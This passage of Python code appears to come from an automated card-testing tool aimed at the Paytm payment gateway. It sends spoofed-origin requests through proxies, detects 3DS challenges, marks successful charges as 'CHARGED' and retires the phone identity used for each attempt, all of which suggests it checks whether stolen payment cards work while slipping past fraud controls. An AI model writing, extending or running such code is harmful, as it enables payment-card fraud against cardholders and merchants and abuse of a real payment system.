                    "origin": "https://securegw.paytmpayments.in",
                    "referer": "https://securegw.paytmpayments.in/",
                },
                params={"id": trans_id} if trans_id else None,
                data=form2_data,
                allow_redirects=True,
                timeout=30,
                proxies=gw_proxies,
            )
        except Exception as e:
            return "ERROR", f"GW step2: {str(e)[:60]}", ip_addr
        result = _check_3ds(r2.text, ip_addr)
        if result:
            _retire(phone)
            return result
        res = _read_gateway_result(r2.text)
        if res:
            if res[0] == "CHARGED":
                _retire(phone)
            return (*res, ip_addr)
        status = extract_field(r2.text, "STATUS")
        return "ERROR", f"Unknown STATUS: {status or 'N/A'}", ip_addr
    except Exception as e:
        return "ERROR", f"{str(e)[:80]}", ip_addr or "N/A"
    finally:
        try:
            session.close()
        except Exception:
            pass
